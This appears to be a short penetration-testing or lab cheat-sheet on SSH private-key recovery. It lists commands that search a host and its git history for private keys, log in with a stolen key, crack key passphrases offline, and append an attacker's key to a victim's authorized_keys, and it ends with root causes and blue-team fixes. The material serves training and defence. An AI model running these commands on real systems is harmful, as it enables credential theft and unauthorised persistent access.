# SSH Private-Key Recovery

A private key left on the box — misplaced, deleted-but-recoverable, or readable via another
flaw — used to log in as a higher-privileged user or root. ~3 boxes (lateral + root).

## Find keys

```bash
find / -name 'id_*' -o -name '*.pem' 2>/dev/null
ls -la /home/*/.ssh /root/.ssh 2>/dev/null
git -C /path/with/.git log --all -p 2>/dev/null | grep -A30 'PRIVATE KEY'   # deleted keys
```

## Use them

```bash
chmod 600 loot_key
ssh -i loot_key user@$TARGET

# passphrase-protected? crack it offline:
ssh2john loot_key > key.hash
john --wordlist=/usr/share/wordlists/rockyou.txt key.hash
```

**Key planting** is the inverse: with write access to a user's `authorized_keys` (via LFI +
a writable path), an attacker-controlled public key is appended to log straight in.

```bash
echo 'ssh-ed25519 AAAA... boaz' >> /home/victim/.ssh/authorized_keys
```

## Root cause & fix

Keys stored insecurely (world-readable, committed to VCS, in backups), weak/absent
passphrases, or writable `authorized_keys`.

**Fix (blue team):** keys `0600`, never in VCS/backups (secret-scan repos); strong
passphrases or short-lived certificates; lock down `authorized_keys`; `PermitRootLogin
prohibit-password`; rotate exposed keys.
